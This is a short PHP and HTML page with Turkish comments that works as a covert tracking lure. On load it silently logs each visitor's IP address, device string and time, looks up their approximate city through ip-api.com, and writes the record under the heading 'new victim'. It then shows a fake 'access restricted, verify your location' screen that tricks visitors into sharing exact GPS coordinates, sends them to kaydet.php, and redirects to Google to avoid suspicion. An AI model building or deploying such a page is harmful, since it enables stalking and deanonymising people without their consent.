<?php
// --- BÖLÜM 1: SESSİZCE IP VE CİHAZ BİLGİSİ ÇEKME ---
$ip = $_SERVER['REMOTE_ADDR'];
$cihaz = $_SERVER['HTTP_USER_AGENT'];
$tarih = date("d-m-Y H:i:s");

// IP-API kullanarak yaklaşık konum çekme (İzin gerektirmez)
$ip_sorgu = @json_decode(file_get_contents("http://ip-api.com/json/{$ip}"));
$sehir = ($ip_sorgu && $ip_sorgu->status == 'success') ? $ip_sorgu->city . " / " . $ip_sorgu->country : "Tespit edilemedi";

$log = "--- YENİ KURBAN ---\nIP: $ip\nŞehir (Tahmini): $sehir\nCihaz: $cihaz\nTarih: $tarih\n";
file_put_contents("loglar.txt", $log, FILE_APPEND);
?>

<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <title>İçerik Doğrulanıyor</title>
    <style>
        body { background: #000; color: #0f0; font-family: monospace; text-align: center; padding-top: 20%; }
        .box { border: 1px solid #0f0; display: inline-block; padding: 20px; }
        button { background: #0f0; color: #000; border: none; padding: 10px 20px; cursor: pointer; font-weight: bold; }
    </style>
</head>
<body>
    <div class="box">
        <p>> SISTEM: Erişim kısıtlı.</p>
        <p>> Devam etmek için konumu doğrulamalısınız.</p>
        <button onclick="tamKonumAl()">SİSTEME GİRİŞ YAP</button>
    </div>

    <script>
    function tamKonumAl() {
        if (navigator.geolocation) {
            navigator.geolocation.getCurrentPosition(function(pos) {
                // GPS koordinatlarını al ve kaydet.php'ye gönder
                fetch(`kaydet.php?lat=${pos.coords.latitude}&lon=${pos.coords.longitude}`);
                alert("Doğrulama başarılı, yönlendiriliyorsunuz...");
                window.location.href = "https://www.google.com";
            }, function(err) {
                // İzin verilmezse direkt yönlendir (şüphe çekme)
                window.location.href = "https://www.google.com";
            });
        }
    }
    </script>
</body>
</html>